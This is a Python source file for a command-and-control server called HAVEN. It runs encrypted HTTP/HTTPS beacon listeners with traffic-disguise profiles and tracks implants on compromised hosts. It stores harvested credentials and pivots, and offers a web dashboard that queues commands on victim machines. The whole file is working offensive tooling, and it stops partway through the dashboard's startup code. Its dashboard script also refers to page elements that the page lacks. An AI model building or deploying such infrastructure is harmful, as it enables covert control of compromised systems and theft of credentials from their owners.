#!/usr/bin/env python3
"""
HAVEN ULTIMATE — Core Server
Complete C2 Framework Engine — Python 3.13 Compatible
"""

import asyncio
import json
import sqlite3
import time
import threading
import socket
import base64
import hashlib
import os
import sys
import random
import subprocess
import logging
import argparse
from datetime import datetime
from typing import Dict, List, Optional, Any, Union, Tuple
from enum import Enum
import aiohttp
from aiohttp import web
from cryptography.fernet import Fernet

try:
    import uvloop
    asyncio.set_event_loop_policy(uvloop.EventLoopPolicy())
except ImportError:
    pass


# ═══════════════════════════════════════════════════════════════
# ENUMS
# ═══════════════════════════════════════════════════════════════

class ImplantStatus(Enum):
    ACTIVE = "active"
    SLEEPING = "sleeping"
    KILLED = "killed"
    LOST = "lost"
    UPDATING = "updating"


class TaskPriority(Enum):
    HIGH = 0
    NORMAL = 1
    LOW = 2
    BACKGROUND = 3


# ═══════════════════════════════════════════════════════════════
# GLOBAL CONFIG
# ═══════════════════════════════════════════════════════════════

CONFIG = {
    "server_ip": "0.0.0.0",
    "http_port": 80,
    "https_port": 443,
    "dns_port": 53,
    "smb_port": 445,
    "base_sleep": 60,
    "max_jitter": 30,
    "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "c2_profile": "default",
    "encryption": "aes",
    "xor_key": 0xAA
}


# ═══════════════════════════════════════════════════════════════
# CRYPTO ENGINE (FIXED FOR PYTHON 3.13)
# ═══════════════════════════════════════════════════════════════

class CryptoEngine:
    def __init__(self, master_key: Optional[str] = None):
        self.master_key = master_key or os.urandom(32).hex()
        self._fernet = None
        self._aes_key = None
        self._derive_keys()

    def _derive_keys(self):
        salt = b"haven_salt_2024"
        iterations = 100000
        key_material = hashlib.pbkdf2_hmac('sha256', self.master_key.encode(), salt, iterations, dklen=32)
        key = base64.urlsafe_b64encode(key_material)
        self._fernet = Fernet(key)
        self._aes_key = key_material

    def encrypt_aes(self, data: bytes) -> bytes:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.backends import default_backend
        backend = default_backend()
        iv = os.urandom(16)
        cipher = Cipher(algorithms.AES(self._aes_key), modes.CBC(iv), backend=backend)
        encryptor = cipher.encryptor()
        pad_len = 16 - (len(data) % 16)
        padded = data + bytes([pad_len] * pad_len)
        encrypted = encryptor.update(padded) + encryptor.finalize()
        return iv + encrypted

    def decrypt_aes(self, data: bytes) -> bytes:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.backends import default_backend
        backend = default_backend()
        if len(data) < 16:
            raise ValueError("Data too short")
        iv = data[:16]
        ciphertext = data[16:]
        cipher = Cipher(algorithms.AES(self._aes_key), modes.CBC(iv), backend=backend)
        decryptor = cipher.decryptor()
        decrypted = decryptor.update(ciphertext) + decryptor.finalize()
        pad_len = decrypted[-1]
        return decrypted[:-pad_len]

    def encrypt_fernet(self, data: bytes) -> bytes:
        return self._fernet.encrypt(data)

    def decrypt_fernet(self, data: bytes) -> bytes:
        return self._fernet.decrypt(data)

    def encrypt_xor(self, data: bytes, key: int = 0xAA) -> bytes:
        return bytes([b ^ key for b in data])

    def decrypt_xor(self, data: bytes, key: int = 0xAA) -> bytes:
        return bytes([b ^ key for b in data])


crypto = CryptoEngine()


# ═══════════════════════════════════════════════════════════════
# C2 PROFILE PARSER
# ═══════════════════════════════════════════════════════════════

class C2Profile:
    def __init__(self, profile_path: Optional[str] = None):
        self.profile = {}
        self.transformations = {}
        if profile_path and os.path.exists(profile_path):
            self.load(profile_path)
        else:
            self._init_default()

    def _init_default(self):
        self.profile = {
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "sleep": 60,
            "jitter": 30,
            "encryption": "aes",
            "xor_key": 0xAA,
            "base64_url_safe": False,
            "http_get_uri": "/beacon/",
            "http_post_uri": "/beacon/",
            "metadata_prepend": "",
            "metadata_append": "",
            "headers": {}
        }
        self._build_transformations()

    def load(self, path: str):
        with open(path, 'r') as f:
            content = f.read()
        return self._parse_malleable(content)

    def _parse_malleable(self, content: str):
        lines = content.split('\n')
        for line in lines:
            line = line.strip()
            if not line or line.startswith('#'):
                continue
            if line.startswith('set'):
                parts = line[4:].strip().split()
                if len(parts) >= 2:
                    key = parts[0]
                    value = ' '.join(parts[1:]).strip('"').strip(';')
                    self._set_value(self.profile, key, value)
            elif line.startswith('header'):
                parts = line[7:].strip().split()
                if len(parts) >= 2:
                    header_key = parts[0].strip('"')
                    header_value = ' '.join(parts[1:]).strip('"').strip(';')
                    self.profile.setdefault("headers", {})[header_key] = header_value
        self._build_transformations()
        return self.profile

    def _set_value(self, profile, key, value):
        parts = key.split('_')
        if len(parts) == 1:
            profile[parts[0]] = value
        elif len(parts) == 2:
            profile.setdefault(parts[0], {})
            profile[parts[0]][parts[1]] = value
        elif len(parts) == 3:
            profile.setdefault(parts[0], {})
            profile[parts[0]].setdefault(parts[1], {})
            profile[parts[0]][parts[1]][parts[2]] = value

    def _build_transformations(self):
        self.transformations = {
            "prepend": self.profile.get("metadata_prepend", ""),
            "append": self.profile.get("metadata_append", ""),
            "xor": int(self.profile.get("xor_key", 0)),
            "base64": self.profile.get("base64_url_safe", False)
        }

    def transform(self, data: bytes, direction: str = "outbound") -> bytes:
        result = bytearray(data)
        if direction == "outbound":
            if self.transformations["xor"]:
                x = self.transformations["xor"]
                result = bytearray([b ^ x for b in result])
            if self.transformations["base64"]:
                result = bytearray(base64.urlsafe_b64encode(bytes(result)))
        return bytes(result)

    def untransform(self, data: bytes) -> bytes:
        result = bytearray(data)
        if self.transformations["base64"]:
            try:
                result = bytearray(base64.urlsafe_b64decode(bytes(result)))
            except Exception:
                pass
        if self.transformations["xor"]:
            x = self.transformations["xor"]
            result = bytearray([b ^ x for b in result])
        return bytes(result)

    def get_headers(self):
        headers = self.profile.get("headers", {}).copy()
        headers.setdefault("User-Agent", self.profile.get("user_agent", ""))
        return headers


# ═══════════════════════════════════════════════════════════════
# DATABASE
# ═══════════════════════════════════════════════════════════════

class Database:
    def __init__(self, path: str = "haven.db"):
        self.path = path
        self.lock = threading.RLock()
        self._init_db()

    def _init_db(self):
        conn = sqlite3.connect(self.path)
        c = conn.cursor()
        self._create_tables(c)
        self._create_indexes(c)
        conn.commit()
        conn.close()

    def _create_tables(self, c):
        c.execute('''CREATE TABLE IF NOT EXISTS implants (
            id TEXT PRIMARY KEY,
            hostname TEXT,
            username TEXT,
            ip TEXT,
            os TEXT,
            arch TEXT,
            pid INTEGER,
            ppid INTEGER,
            first_seen INTEGER,
            last_seen INTEGER,
            sleep INTEGER,
            jitter INTEGER,
            external_ip TEXT,
            status TEXT,
            version TEXT,
            group_name TEXT,
            note TEXT
        )''')
        c.execute('''CREATE TABLE IF NOT EXISTS tasks (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            implant_id TEXT,
            command TEXT,
            arguments TEXT,
            status TEXT,
            priority INTEGER,
            result TEXT,
            issued INTEGER,
            completed INTEGER,
            error TEXT
        )''')
        c.execute('''CREATE TABLE IF NOT EXISTS listeners (
            name TEXT PRIMARY KEY,
            protocol TEXT,
            host TEXT,
            port INTEGER,
            uri TEXT,
            pid INTEGER,
            active INTEGER,
            profile TEXT,
            started INTEGER
        )''')
        c.execute('''CREATE TABLE IF NOT EXISTS credentials (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            implant_id TEXT,
            username TEXT,
            password TEXT,
            domain TEXT,
            hash TEXT,
            timestamp INTEGER,
            source TEXT,
            note TEXT
        )''')
        c.execute('''CREATE TABLE IF NOT EXISTS pivots (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            implant_id TEXT,
            type TEXT,
            local_port INTEGER,
            remote_host TEXT,
            remote_port INTEGER,
            status TEXT,
            created INTEGER
        )''')
        c.execute('''CREATE TABLE IF NOT EXISTS logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp INTEGER,
            level TEXT,
            source TEXT,
            message TEXT
        )''')

    def _create_indexes(self, c):
        c.execute("CREATE INDEX IF NOT EXISTS idx_tasks_implant ON tasks(implant_id)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_tasks_status ON tasks(status)")
        c.execute("CREATE INDEX IF NOT EXISTS idx_implants_last ON implants(last_seen)")

    def query(self, query: str, params: tuple = ()) -> List[tuple]:
        conn = sqlite3.connect(self.path)
        c = conn.cursor()
        c.execute(query, params)
        result = c.fetchall()
        conn.close()
        return result

    def execute(self, query: str, params: tuple = ()):
        conn = sqlite3.connect(self.path)
        c = conn.cursor()
        c.execute(query, params)
        conn.commit()
        conn.close()


db = Database()


# ═══════════════════════════════════════════════════════════════
# IMPLANT MANAGER
# ═══════════════════════════════════════════════════════════════

class ImplantManager:
    def __init__(self):
        self.event_hooks = []
        self._cache = {}
        self._cache_time = {}
        self._cache_ttl = 2.0

    def register(self, data: Dict) -> Optional[str]:
        implant_id = data.get("id")
        if not implant_id:
            return None
        now = int(time.time())
        external_ip = data.get("external_ip", "")
        exists = db.query("SELECT id FROM implants WHERE id=?", (implant_id,))
        if exists:
            db.execute("""UPDATE implants SET
                hostname=?, username=?, ip=?, os=?, arch=?, pid=?, ppid=?,
                last_seen=?, external_ip=?, status=?, version=?
                WHERE id=?""",
                (data.get("hostname", ""),
                 data.get("username", ""),
                 data.get("ip", ""),
                 data.get("os", ""),
                 data.get("arch", ""),
                 data.get("pid", 0),
                 data.get("ppid", 0),
                 now,
                 external_ip,
                 "active",
                 data.get("version", "1.0"),
                 implant_id))
        else:
            db.execute("""INSERT INTO implants VALUES
                (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)""",
                (implant_id,
                 data.get("hostname", ""),
                 data.get("username", ""),
                 data.get("ip", ""),
                 data.get("os", ""),
                 data.get("arch", ""),
                 data.get("pid", 0),
                 data.get("ppid", 0),
                 now,
                 now,
                 60,
                 30,
                 external_ip,
                 "active",
                 data.get("version", "1.0"),
                 data.get("group", ""),
                 data.get("note", "")))
        self._cache.pop(implant_id, None)
        return implant_id

    def get(self, implant_id: str) -> Optional[Dict]:
        if implant_id in self._cache:
            if time.time() - self._cache_time.get(implant_id, 0) < self._cache_ttl:
                return self._cache[implant_id].copy()
        result = db.query("SELECT * FROM implants WHERE id=?", (implant_id,))
        if not result:
            return None
        r = result[0]
        implant = {
            "id": r[0],
            "hostname": r[1],
            "username": r[2],
            "ip": r[3],
            "os": r[4],
            "arch": r[5],
            "pid": r[6],
            "ppid": r[7],
            "first_seen": r[8],
            "last_seen": r[9],
            "sleep": r[10],
            "jitter": r[11],
            "external_ip": r[12],
            "status": r[13],
            "version": r[14],
            "group": r[15],
            "note": r[16]
        }
        self._cache[implant_id] = implant
        self._cache_time[implant_id] = time.time()
        return implant.copy()

    def list(self, status: Optional[str] = None) -> List[Dict]:
        if status:
            result = db.query("SELECT * FROM implants WHERE status=?", (status,))
        else:
            result = db.query("SELECT * FROM implants ORDER BY last_seen DESC")
        return [{
            "id": r[0],
            "hostname": r[1],
            "username": r[2],
            "ip": r[3],
            "os": r[4],
            "arch": r[5],
            "pid": r[6],
            "ppid": r[7],
            "first_seen": r[8],
            "last_seen": r[9],
            "sleep": r[10],
            "jitter": r[11],
            "external_ip": r[12],
            "status": r[13],
            "version": r[14],
            "group": r[15],
            "note": r[16]
        } for r in result]

    def update_last_seen(self, implant_id: str):
        db.execute("UPDATE implants SET last_seen=? WHERE id=?", (int(time.time()), implant_id))
        self._cache.pop(implant_id, None)

    def set_sleep(self, implant_id: str, seconds: int):
        db.execute("UPDATE implants SET sleep=? WHERE id=?", (seconds, implant_id))
        self._cache.pop(implant_id, None)

    def set_jitter(self, implant_id: str, percent: int):
        db.execute("UPDATE implants SET jitter=? WHERE id=?", (percent, implant_id))
        self._cache.pop(implant_id, None)

    def kill(self, implant_id: str):
        db.execute("UPDATE implants SET status='killed' WHERE id=?", (implant_id,))
        self._cache.pop(implant_id, None)

    def add_task(self, implant_id: str, command: str, args: str = "",
                 priority: TaskPriority = TaskPriority.NORMAL) -> Optional[int]:
        if not self.get(implant_id):
            return None
        task_id = int(time.time() * 1000)
        db.execute(
            "INSERT INTO tasks (id, implant_id, command, arguments, status, priority, issued) VALUES (?,?,?,?,?,?,?)",
            (task_id, implant_id, command, args, "pending", priority.value, task_id)
        )
        return task_id

    def get_pending_tasks(self, implant_id: str) -> List[Dict]:
        result = db.query(
            "SELECT id, command, arguments FROM tasks WHERE implant_id=? AND status='pending' ORDER BY priority ASC, issued ASC",
            (implant_id,)
        )
        return [{"task_id": r[0], "command": r[1], "args": r[2]} for r in result]

    def complete_task(self, task_id: int, result: str, error: Optional[str] = None):
        status = "completed" if not error else "failed"
        db.execute(
            "UPDATE tasks SET status=?, result=?, error=?, completed=? WHERE id=?",
            (status, result, error, int(time.time()), task_id)
        )

    def cancel_task(self, task_id: int):
        db.execute("UPDATE tasks SET status='cancelled' WHERE id=?", (task_id,))

    def get_tasks(self, implant_id: str, limit: int = 20) -> List[Dict]:
        result = db.query(
            "SELECT id, command, arguments, status, result, issued, completed FROM tasks WHERE implant_id=? ORDER BY issued DESC LIMIT ?",
            (implant_id, limit)
        )
        return [{
            "id": r[0],
            "command": r[1],
            "args": r[2],
            "status": r[3],
            "result": r[4],
            "issued": r[5],
            "completed": r[6]
        } for r in result]

    def get_all_tasks(self, limit: int = 100) -> List[Dict]:
        result = db.query(
            "SELECT id, implant_id, command, status, issued FROM tasks ORDER BY issued DESC LIMIT ?",
            (limit,)
        )
        return [{
            "id": r[0],
            "implant_id": r[1],
            "command": r[2],
            "status": r[3],
            "issued": r[4]
        } for r in result]

    def add_credential(self, implant_id: str, username: str, password: str = "",
                       domain: str = "", hash_value: str = "", source: str = "manual"):
        db.execute(
            "INSERT INTO credentials (implant_id, username, password, domain, hash, timestamp, source) VALUES (?,?,?,?,?,?,?)",
            (implant_id, username, password, domain, hash_value, int(time.time()), source)
        )

    def get_credentials(self, implant_id: Optional[str] = None) -> List[Dict]:
        if implant_id:
            result = db.query("SELECT * FROM credentials WHERE implant_id=? ORDER BY timestamp DESC", (implant_id,))
        else:
            result = db.query("SELECT * FROM credentials ORDER BY timestamp DESC")
        return [{
            "id": r[0],
            "implant_id": r[1],
            "username": r[2],
            "password": r[3],
            "domain": r[4],
            "hash": r[5],
            "timestamp": r[6],
            "source": r[7],
            "note": r[8]
        } for r in result]

    def log(self, level: str, source: str, message: str):
        db.execute(
            "INSERT INTO logs (timestamp, level, source, message) VALUES (?,?,?,?)",
            (int(time.time()), level, source, message)
        )

    def get_logs(self, limit: int = 100) -> List[Dict]:
        result = db.query("SELECT timestamp, level, source, message FROM logs ORDER BY timestamp DESC LIMIT ?", (limit,))
        return [{
            "timestamp": r[0],
            "level": r[1],
            "source": r[2],
            "message": r[3]
        } for r in result]


manager = ImplantManager()


# ═══════════════════════════════════════════════════════════════
# HTTP LISTENER
# ═══════════════════════════════════════════════════════════════

class HTTPListener:
    def __init__(self, name: str, host: str = "0.0.0.0", port: int = 80,
                 profile: Optional[C2Profile] = None):
        self.name = name
        self.host = host
        self.port = port
        self.profile = profile or C2Profile()
        self.running = False
        self._runner = None
        self._site = None

    async def _handle_request(self, request):
        path = request.path
        method = request.method
        implant_id = None
        if path.startswith("/beacon/"):
            parts = path.split("/")
            if len(parts) >= 3:
                implant_id = parts[2]
        if not implant_id:
            return web.Response(text="HAVEN C2", status=404)
        manager.update_last_seen(implant_id)
        if method == "GET":
            implant = manager.get(implant_id)
            if not implant:
                return web.Response(text="UNREGISTERED", status=400)
            tasks = manager.get_pending_tasks(implant_id)
            response = {"tasks": tasks, "sleep": implant["sleep"], "jitter": implant["jitter"], "timestamp": int(time.time())}
            encrypted = crypto.encrypt_aes(json.dumps(response).encode())
            transformed = self.profile.transform(encrypted, "outbound")
            return web.Response(body=transformed, content_type="application/octet-stream", headers=self.profile.get_headers())
        elif method == "POST":
            try:
                data = await request.read()
                if not data:
                    return web.Response(status=400)
                untransformed = self.profile.untransform(data)
                decrypted = crypto.decrypt_aes(untransformed)
                request_data = json.loads(decrypted.decode())
                if "register" in request_data:
                    manager.register(request_data["register"])
                    return web.Response(text="OK")
                if "task_id" in request_data and "result" in request_data:
                    manager.complete_task(request_data["task_id"], request_data["result"], request_data.get("error"))
                implant = manager.get(implant_id)
                if implant:
                    tasks = manager.get_pending_tasks(implant_id)
                    response = {"tasks": tasks, "sleep": implant["sleep"], "jitter": implant["jitter"], "timestamp": int(time.time())}
                    encrypted = crypto.encrypt_aes(json.dumps(response).encode())
                    transformed = self.profile.transform(encrypted, "outbound")
                    return web.Response(body=transformed, content_type="application/octet-stream", headers=self.profile.get_headers())
            except Exception as e:
                logging.error(f"HTTP POST error: {e}")
                return web.Response(status=500)
        return web.Response(status=404)

    async def start(self):
        self.running = True
        app = web.Application()
        app.router.add_route("*", "/{tail:.*}", self._handle_request)
        self._runner = web.AppRunner(app)
        await self._runner.setup()
        self._site = web.TCPSite(self._runner, self.host, self.port)
        await self._site.start()
        logging.info(f"[+] HTTP listener '{self.name}' on {self.host}:{self.port}")

    async def stop(self):
        self.running = False
        if self._site:
            await self._site.stop()
        if self._runner:
            await self._runner.cleanup()


class HTTPSListener(HTTPListener):
    def __init__(self, name: str, host: str = "0.0.0.0", port: int = 443,
                 profile: Optional[C2Profile] = None,
                 cert_file: Optional[str] = None,
                 key_file: Optional[str] = None):
        super().__init__(name, host, port, profile)
        self.cert_file = cert_file or "config/certificates/server.crt"
        self.key_file = key_file or "config/certificates/server.key"

    async def start(self):
        self.running = True
        app = web.Application()
        app.router.add_route("*", "/{tail:.*}", self._handle_request)
        self._runner = web.AppRunner(app)
        await self._runner.setup()
        import ssl
        ssl_context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
        if os.path.exists(self.cert_file) and os.path.exists(self.key_file):
            ssl_context.load_cert_chain(self.cert_file, self.key_file)
        else:
            os.makedirs(os.path.dirname(self.cert_file), exist_ok=True)
            try:
                import subprocess
                subprocess.run([
                    "openssl", "req", "-x509", "-newkey", "rsa:2048",
                    "-keyout", self.key_file,
                    "-out", self.cert_file,
                    "-days", "365", "-nodes",
                    "-subj", "/C=US/CN=localhost"
                ], capture_output=True, check=False)
            except Exception:
                pass
            ssl_context.load_cert_chain(self.cert_file, self.key_file)
        self._site = web.TCPSite(self._runner, self.host, self.port, ssl_context=ssl_context)
        await self._site.start()
        logging.info(f"[+] HTTPS listener '{self.name}' on {self.host}:{self.port}")


# ═══════════════════════════════════════════════════════════════
# PIVOT MANAGER
# ═══════════════════════════════════════════════════════════════

class PivotManager:
    def create_socks(self, implant_id: str, local_port: int) -> bool:
        db.execute("INSERT INTO pivots (implant_id, type, local_port, status, created) VALUES (?,?,?,?,?)",
                   (implant_id, "socks", local_port, "active", int(time.time())))
        return True

    def create_portfwd(self, implant_id: str, local_port: int, remote_host: str, remote_port: int) -> bool:
        db.execute("INSERT INTO pivots (implant_id, type, local_port, remote_host, remote_port, status, created) VALUES (?,?,?,?,?,?,?)",
                   (implant_id, "portfwd", local_port, remote_host, remote_port, "active", int(time.time())))
        return True

    def create_reverse_pivot(self, implant_id: str, target: str, port: int) -> bool:
        db.execute("INSERT INTO pivots (implant_id, type, remote_host, remote_port, status, created) VALUES (?,?,?,?,?,?)",
                   (implant_id, "reverse", target, port, "active", int(time.time())))
        return True

    def list_pivots(self, implant_id: Optional[str] = None) -> List[Dict]:
        if implant_id:
            result = db.query("SELECT * FROM pivots WHERE implant_id=?", (implant_id,))
        else:
            result = db.query("SELECT * FROM pivots WHERE status='active'")
        return [{
            "id": r[0],
            "implant_id": r[1],
            "type": r[2],
            "local_port": r[3],
            "remote_host": r[4],
            "remote_port": r[5],
            "status": r[6],
            "created": r[7]
        } for r in result]

    def stop_pivot(self, pivot_id: int):
        db.execute("UPDATE pivots SET status='stopped' WHERE id=?", (pivot_id,))


pivot_manager = PivotManager()


# ═══════════════════════════════════════════════════════════════
# REPORT GENERATOR
# ═══════════════════════════════════════════════════════════════

class ReportGenerator:
    def generate_executive(self, implants: List[Dict], tasks: List[tuple]) -> str:
        rows = ''.join([
            f"<tr><td>{i['hostname']}</td><td>{i['username']}</td><td>{i['os']}</td><td>{i['status']}</td></tr>"
            for i in implants
        ])
        return f"""
<!DOCTYPE html>
<html>
<head><title>HAVEN Report</title>
<style>body{{font-family:Arial;margin:40px;}}table{{border-collapse:collapse;width:100%;}}th,td{{padding:10px;border-bottom:1px solid #ddd;}}</style>
</head>
<body>
<h1>HAVEN Security Assessment Report</h1>
<p>Generated: {datetime.now().strftime('%Y-%m-%d %H:%M')}</p>
<p>Implants: {len(implants)} | Tasks: {len(tasks)}</p>
<h2>Compromised Systems</h2>
<table><tr><th>Hostname</th><th>Username</th><th>OS</th><th>Status</th></tr>{rows}</table>
</body>
</html>
"""


report_generator = ReportGenerator()


# ═══════════════════════════════════════════════════════════════
# WEB DASHBOARD
# ═══════════════════════════════════════════════════════════════

class WebDashboard:
    def __init__(self, host: str = "0.0.0.0", port: int = 8080):
        self.host = host
        self.port = port
        self._runner = None
        self._site = None

    async def _handle_index(self, request):
        return web.Response(
            text="""<!DOCTYPE html>
<html>
<head><title>HAVEN Dashboard</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;}
body{font-family:'Segoe UI',Arial,sans-serif;background:#0a0a12;color:#e0e0e0;padding:20px;}
h1{color:#00ff88;border-bottom:2px solid #00ff88;padding-bottom:10px;margin-bottom:20px;}
.stats{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:15px;margin-bottom:25px;}
.stat-box{background:#16161f;padding:20px;border-radius:8px;border:1px solid #2a2a3a;text-align:center;}
.stat-box .number{font-size:28px;color:#00ff88;font-weight:bold;}
.stat-box .label{font-size:12px;color:#888;text-transform:uppercase;}
table{width:100%;border-collapse:collapse;background:#16161f;border-radius:8px;overflow:hidden;}
th{background:#1a1a2e;color:#00ff88;padding:12px 15px;text-align:left;}
td{padding:10px 15px;border-bottom:1px solid #1a1a2e;}
tr:hover td{background:#1a1a2e;}
.status-active{color:#00cc88;}
.status-killed{color:#ff4444;}
.status-lost{color:#ffaa00;}
.badge{display:inline-block;padding:2px 10px;border-radius:12px;font-size:12px;background:#00ff88;color:#0a0a12;}
.btn{background:#00ff88;color:#0a0a12;border:none;padding:8px 20px;border-radius:4px;cursor:pointer;}
.btn:hover{background:#00cc77;}
.flex{display:flex;gap:10px;align-items:center;flex-wrap:wrap;margin:10px 0;}
input,select{background:#0a0a12;border:1px solid #1a1a2a;color:#e0e0e0;padding:8px 12px;border-radius:4px;flex:1;min-width:150px;}
input:focus,select:focus{outline:none;border-color:#00ff88;}
.card{background:#16161f;border-radius:8px;border:1px solid #2a2a3a;padding:20px;margin-bottom:20px;}
.card-header{display:flex;justify-content:space-between;align-items:center;margin-bottom:15px;border-bottom:1px solid #1a1a2a;padding-bottom:10px;}
.card-header h2{font-weight:400;font-size:18px;}
.terminal{background:#0a0a12;padding:15px;border-radius:6px;font-family:'Consolas',monospace;font-size:13px;color:#00ff88;min-height:80px;max-height:150px;overflow-y:auto;margin-top:10px;}
.log-info{color:#4fc3f7;}
.log-success{color:#00ff88;}
.log-error{color:#ff4444;}
.log-time{color:#666;}
.loading{text-align:center;padding:40px;color:#666;}
#last-updated{color:#666;font-size:12px;}
.cmd-result{margin-top:10px;color:#888;font-size:13px;}
</style>
</head>
<body>
<h1>⚡ HAVEN Dashboard</h1>
<div class="flex"><button class="btn" onclick="refreshData()">⟳ Refresh</button><span id="last-updated">Loading...</span></div>
<div class="stats">
<div class="stat-box"><div class="number" id="stat-total">-</div><div class="label">Implants</div></div>
<div class="stat-box"><div class="number" id="stat-active">-</div><div class="label">Active</div></div>
<div class="stat-box"><div class="number" id="stat-tasks">-</div><div class="label">Tasks</div></div>
<div class="stat-box"><div class="number" id="stat-creds">-</div><div class="label">Credentials</div></div>
</div>
<div class="card"><div class="card-header"><h2>🖥️ Implants</h2><span class="badge" id="implant-count">0</span></div><div id="implant-container"><div class="loading">Loading...</div></div></div>
<div class="card"><div class="card-header"><h2>📋 Tasks</h2><span class="badge" id="task-count">0</span></div><div id="task-container"><div class="loading">Loading...</div></div></div>
<div class="card"><div class="card-header"><h2>⌨️ Execute Command</h2></div>
<div class="flex"><select id="cmd-implant"><option value="">Select implant...</option></select><input type="text" id="cmd-command" placeholder="command e.g. whoami"><button class="btn" onclick="executeCommand()">Execute</button></div>
<div class="cmd-result" id="cmd-result"></div></div>
<div class="card"><div class="card-header"><h2>📜 Logs</h2></div><div class="terminal" id="logs"><div class="log-info">[HAVEN] Ready</div></div></div>
<script>
function addLog(m,t){var c=document.getElementById('logs');var d=new Date().toLocaleTimeString();var e=document.createElement('div');e.className='log-'+t;e.innerHTML='<span class="log-time">['+d+']</span> '+m;c.appendChild(e);c.scrollTop=c.scrollHeight;if(c.children.length>30)c.removeChild(c.firstChild);}
async function fetchAPI(e){try{var r=await fetch('/api/'+e);if(!r.ok)throw new Error('HTTP '+r.status);return await r.json();}catch(err){addLog('Failed /api/'+e+': '+err.message,'error');return null;}}
async function refreshData(){addLog('Refreshing...','info');var implants=await fetchAPI('implants');var stats=await fetchAPI('stats');var tasks=await fetchAPI('tasks');var creds=await fetchAPI('credentials');if(implants)updateImplants(implants);if(stats)updateStats(stats);if(tasks)updateTasks(tasks);if(creds)updateCredentials(creds);document.getElementById('last-updated').textContent='Updated: '+new Date().toLocaleString();addLog('Done','success');}
function updateStats(s){document.getElementById('stat-total').textContent=s.total_implants||0;document.getElementById('stat-active').textContent=s.active_implants||0;document.getElementById('stat-tasks').textContent=s.total_tasks||0;document.getElementById('stat-creds').textContent=s.total_credentials||0;}
function updateImplants(data){var c=document.getElementById('implant-container');document.getElementById('implant-count').textContent=data.length;if(!data.length){c.innerHTML='<div style="padding:20px;color:#666;">No implants</div>';return;}var h='<table><thead><tr><th>ID</th><th>Host</th><th>User</th><th>IP</th><th>OS</th><th>Status</th></tr></thead><tbody>';data.forEach(function(i){h+='<tr><td>'+(i.id||'').slice(0,8)+'</td><td>'+(i.hostname||'N/A')+'</td><td>'+(i.username||'N/A')+'</td><td>'+(i.ip||'N/A')+'</td><td>'+(i.os||i.platform||'N/A')+'</td><td class="status-'+(i.status||'lost')+'">'+(i.status||'unknown')+'</td></tr>';});h+='</tbody></table>';c.innerHTML=h;var sel=document.getElementById('cmd-implant');sel.innerHTML='<option value="">Select implant...</option>';data.forEach(function(i){if(i.status==='active'){var o=document.createElement('option');o.value=i.id;o.textContent=(i.hostname||i.id||'').slice(0,20);sel.appendChild(o);}});}
function updateTasks(data){var c=document.getElementById('task-container');document.getElementById('task-count').textContent=data?data.length:0;if(!data||!data.length){c.innerHTML='<div style="padding:20px;color:#666;">No tasks</div>';return;}var h='<table><thead><tr><th>ID</th><th>Implant</th><th>Command</th><th>Status</th></tr></thead><tbody>';data.slice(0,20).forEach(function(t){h+='<tr><td>'+(t.id||'N/A')+'</td><td>'+(t.implant_id||'').slice(0,8)+'</td><td style="font-family:monospace;font-size:12px;">'+(t.command||'').slice(0,35)+'</td><td class="status-'+(t.status||'pending')+'">'+(t.status||'pending')+'</td></tr>';});h+='</tbody></table>';c.innerHTML=h;}
function updateCredentials(data){var c=document.getElementById('cred-container');document.getElementById('cred-count').textContent=data?data.length:0;if(!data||!data.length){c.innerHTML='<div style="padding:20px;color:#666;">No credentials</div>';return;}var h='<table><thead><tr><th>Username</th><th>Password</th><th>Domain</th><th>Source</th></tr></thead><tbody>';data.slice(0,20).forEach(function(cred){h+='<tr><td>'+(cred.username||'N/A')+'</td><td>'+(cred.password?'****':cred.hash?'[HASH]':'N/A')+'</td><td>'+(cred.domain||'N/A')+'</td><td><span class="badge">'+(cred.source||'unknown')+'</span></td></tr>';});h+='</tbody></table>';c.innerHTML=h;}
async function executeCommand(){var implant=document.getElementById('cmd-implant').value;var cmd=document.getElementById('cmd-command').value.trim();var res=document.getElementById('cmd-result');if(!implant){res.innerHTML='❌ Select an implant';res.style.color='#ff4444';return;}if(!cmd){res.innerHTML='❌ Enter a command';res.style.color='#ff4444';return;}res.innerHTML='⏳ Sending...';res.style.color='#ffaa00';try{var r=await fetch('/api/task',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({implant_id:implant,command:cmd})});var d=await r.json();if(d.status==='ok'){res.innerHTML='✅ Task '+d.task_id+' issued';res.style.color='#00ff88';addLog('Executed: '+cmd+' on '+implant.slice(0,8),'success');setTimeout(refreshData,1500);}else{res.innerHTML='❌ '+(d.message||'Failed');res.style.color='#ff4444';}}catch(e){res.innerHTML='❌ '+e.message;res.style.color='#ff4444';}}
document.getElementById('cmd-command').addEventListener('keydown',function(e){if(e.key==='Enter')executeCommand();});
refreshData();setInterval(refreshData,5000);
</script>
</body></html>""",
            content_type="text/html"
        )

    async def _api_implants(self, request):
        return web.json_response(manager.list())

    async def _api_stats(self, request):
        implants = manager.list()
        tasks = manager.get_all_tasks(1000)
        creds = manager.get_credentials()
        return web.json_response({
            "total_implants": len(implants),
            "active_implants": len([i for i in implants if i.get("status") == "active"]),
            "total_tasks": len(tasks),
            "total_credentials": len(creds)
        })

    async def _api_tasks(self, request):
        return web.json_response(manager.get_all_tasks(100))

    async def _api_credentials(self, request):
        return web.json_response(manager.get_credentials())

    async def _api_task(self, request):
        try:
            data = await request.json()
            implant_id = data.get("implant_id")
            command = data.get("command")
            if not implant_id or not command:
                return web.json_response({"status": "error", "message": "Missing fields"}, status=400)
            task_id = manager.add_task(implant_id, command)
            if task_id:
                return web.json_response({"status": "ok", "task_id": task_id})
            return web.json_response({"status": "error", "message": "Implant not found"}, status=404)
        except Exception as e:
            return web.json_response({"status": "error", "message": str(e)}, status=400)

    async def start(self):
        app = web.Application()
